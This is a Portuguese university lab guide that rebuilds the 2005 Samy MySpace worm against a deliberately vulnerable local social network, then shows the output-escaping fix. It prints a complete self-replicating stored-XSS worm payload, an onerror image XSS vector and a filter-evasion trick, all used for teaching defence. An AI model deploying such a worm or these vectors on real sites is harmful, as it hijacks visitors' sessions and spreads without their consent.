# Laboratório — Cross-Site Scripting (XSS)

Professor Thiago Maltempi
FATEC Mogi Mirim — Segurança da Informação (ADS)

Neste laboratório vamos reproduzir, em uma versão simplificada, um dos ataques
mais famosos da história da web: o **worm de Samy Kamkar**, que em 2005 se
espalhou pelo **Myspace** e, em menos de 24 horas, adicionou mais de **1 milhão
de amigos** ao perfil do autor.

Para isso criamos a **FateBook**, uma mini rede social propositalmente
vulnerável a **XSS armazenado** (*stored XSS*).

> **ATENÇÃO:** aplicação exclusivamente didática. O objetivo é *entender* a
> vulnerabilidade para saber preveni-la. Só teste XSS em sistemas seus ou com
> autorização explícita.

---

## 1. O caso Samy (contexto)

Em outubro de 2005, Samy Kamkar publicou no seu perfil do Myspace um código
JavaScript disfarçado. O Myspace permitia que os usuários personalizassem o
perfil com HTML/CSS e *tentava* bloquear JavaScript — mas o filtro era falho.

O script de Samy fazia com que **todo visitante do seu perfil**, sem perceber:

1. passasse a **seguir o Samy**;
2. ganhasse no próprio perfil a frase *"but most of all, samy is my hero"*;
3. tivesse o **próprio perfil infectado** com uma cópia do script.

O item 3 é o que transforma o ataque em um **worm**: cada perfil infectado
passa a infectar quem o visita. O crescimento é exponencial.

---

## 2. Os dois conceitos-chave

**XSS (Cross-Site Scripting)** acontece quando uma aplicação exibe, sem
tratamento, um conteúdo enviado pelo usuário — e esse conteúdo contém código
(HTML/JavaScript) que o navegador acaba **executando**.

Existem variações; aqui usamos o **XSS armazenado**: o código malicioso fica
**salvo no banco** (no campo "Sobre" do perfil) e é executado no navegador de
**cada pessoa que abre aquele perfil**. É a forma mais perigosa, porque atinge
outros usuários — não apenas quem digitou o código.

> É o "irmão" do SQL Injection ([lab anterior](../lab-sqlinjection)): os dois
> nascem da mesma falha — **confiar na entrada do usuário**. A diferença é onde
> o código injetado roda: no SQL Injection, no banco de dados; no XSS, no
> navegador da vítima.

---

## 3. Pré-requisitos e execução

- [Node.js](https://nodejs.org/) **22.13 ou superior** (usamos o `node:sqlite`
  nativo). Confira com `node -v`. Não há dependências para instalar.
- Banco **SQLite em memória**: reiniciar o servidor devolve tudo ao estado
  inicial — ótimo para repetir a demonstração.

Modo **vulnerável** (padrão):

```bash
node server.js
# ou: npm run vulneravel
```

Modo **protegido** (com a correção aplicada):

```bash
npm run protegido
```

Abra **http://localhost:4000**. No topo da página há:

- um seletor **"Entrar como:"** para trocar de usuário (é o "login" do lab —
  sem senha, porque o foco aqui é XSS, não autenticação);
- um selo indicando se o servidor está em **MODO VULNERÁVEL** ou **PROTEGIDO**.

Usuários já cadastrados: **samy** (o atacante, perfil já infectado), **maria**,
**joao** e **ana** (as vítimas).

---

## 4. Demonstração do ataque (passo a passo)

Rode em **modo vulnerável** e siga o roteiro:

1. No topo, clique em **Entrar como: Maria Souza**.
2. Abra o perfil do **Samy Kamkar** (na home).
3. Observe: você é levado(a) de volta ao **perfil da Maria**, que agora exibe
   *"but most of all, samy is my hero"*. A Maria também passou a **seguir o
   Samy** (veja o contador de seguidores dele subir).
4. Agora entre como **João Lima** e visite o perfil da **Maria**
   (não o do Samy!). O João também é infectado — **o worm se propagou** de um
   perfil de vítima para outro.
5. Repita com a **Ana**, visitando o perfil do João ou da Maria. A cada vítima,
   os seguidores do Samy aumentam. Foi assim que ele chegou a 1 milhão.

Repare que a vítima **não digitou nada**: bastou **visitar** um perfil
infectado. Todo o ataque usa a **sessão da própria vítima** (o cookie enviado
automaticamente pelo navegador).

---

## 5. Como o worm funciona (o código)

O perfil do Samy já vem com esta carga no campo "Sobre" (arquivo
`carga-worm.html`):

```html
<span id="samy-payload"><script>
(async function () {
  const eu = await (await fetch("/api/eu")).json();
  if (!eu.login) return;                                   // ninguém logado
  if (eu.login === "samy") return;                         // não infecta o Samy
  if ((eu.sobre || "").includes('id="samy-payload"')) return; // já infectado

  // 1) a vítima passa a seguir o Samy
  await fetch("/api/seguir", { method: "POST", /* ... */ body: JSON.stringify({ alvo: "samy" }) });

  // 2) o worm copia a SI MESMO para o perfil da vítima (propagação)
  const codigo = document.getElementById("samy-payload").outerHTML;
  await fetch("/api/salvar-perfil", { method: "POST", /* ... */ body: JSON.stringify({
    sobre: (eu.sobre || "") + codigo,
    herois: "but most of all, samy is my hero"
  }) });

  // 3) leva a vítima ao próprio perfil, já infectado
  location.href = "/perfil/" + eu.login;
})();
</script></span>
```

Pontos importantes para a aula:

- **Por que executa?** No modo vulnerável, o servidor devolve o campo "Sobre"
  **como HTML puro** dentro da página. O navegador não sabe distinguir código
  "bom" de "malicioso" — ele simplesmente executa o `<script>` que encontrar.
- **Por que se replica?** O elemento tem `id="samy-payload"`, então o próprio
  script consegue ler seu código-fonte (`outerHTML`) e salvá-lo no perfil da
  vítima. Essa autocópia é o que caracteriza um **worm**.
- **As proteções do próprio worm** (`if` iniciais) evitam laços infinitos e
  reinfecção — o worm original do Samy também tinha esse cuidado.

> **Curiosidade — mascarar o código:** o Myspace até removia a palavra
> `javascript`. Samy contornou o filtro quebrando a palavra (`java\nscript`) e
> usando atributos como `onerror`. É a lição de que **filtro por
> "lista de palavras proibidas" não funciona** — sempre há uma forma de driblar.
> Um exemplo clássico que dispensa a tag `<script>`:
> `<img src="x" onerror="alert('XSS')">`. Teste-o no campo "Sobre" (aba
> **✎ meu perfil**) em modo vulnerável.

---

## 6. A correção

Rode agora em **modo protegido** (`npm run protegido`) e repita o roteiro da
seção 4. Nada acontece: o perfil do Samy mostra o código **como texto**, e o
worm não executa nem se propaga.

A diferença está em uma única linha do `server.js`:

```js
// antes de exibir o "Sobre" na página:
const conteudoSobre = SAFE ? `<pre>${escapar(dono.sobre)}</pre>` : dono.sobre;
```

Isso se chama **escape de saída** (*output encoding*): antes de exibir, os
caracteres especiais do HTML são convertidos em entidades —
`<` vira `&lt;`, `>` vira `&gt;`, `"` vira `&quot;`, etc. Assim o navegador
**mostra** o texto `<script>...</script>` em vez de **executá-lo**.

As duas regras de ouro do capítulo, contra XSS:

1. **Não confie nos seus usuários.** Valide o que entra.
2. **Faça o escape do que sai.** Trate todo dado antes de exibi-lo na tela.

> Em aplicações reais você raramente escreve o escape na mão: frameworks de
> template modernos (React, Angular, Thymeleaf, Razor, JSF, etc.) já fazem o
> escape **por padrão**. Quando você precisa aceitar HTML do usuário de
> propósito (um editor de texto rico, por exemplo), use uma biblioteca de
> **sanitização** — como a **AntiSamy** (da OWASP, batizada em homenagem ao
> próprio Samy) ou o **DOMPurify** — que remove apenas as partes perigosas.

---

## 7. Arquivos do laboratório

O HTML, o CSS e o código do servidor ficam em arquivos separados:

| Arquivo | Papel |
| --- | --- |
| `server.js` | Só a lógica: rotas, banco SQLite e o interruptor de proteção (`SAFE`) |
| `carga-worm.html` | A carga do ataque (o worm) que fica salva no perfil do Samy |
| `views/layout.html` | Estrutura da página (cabeçalho, barra de usuários) |
| `views/inicial.html` | Página inicial (lista de perfis) |
| `views/perfil.html` | Página de perfil (onde o "Sobre" é exibido) |
| `views/editar.html` | Formulário de edição do próprio perfil |
| `estilo.css` | Estilos da aplicação |
| `package.json` | Scripts `vulneravel` e `protegido` |

O `server.js` carrega esses arquivos e apenas encaixa os dados nos lugares
marcados com `{{...}}`.

---

## 8. Para explorar depois

- Descubra por que o `onerror` do exemplo `<img>` dispensa a tag `<script>`.
- Pesquise a diferença entre XSS **armazenado**, **refletido** e **DOM-based**.
- Estude o cabeçalho **Content-Security-Policy (CSP)**, uma camada extra que
  pode bloquear scripts inline mesmo que um XSS passe.
- Leia o relato do próprio Samy e o código original em <https://samy.pl/popular/>.
- Conheça o **OWASP Top 10** e a **XSS Filter Evasion Cheat Sheet**.
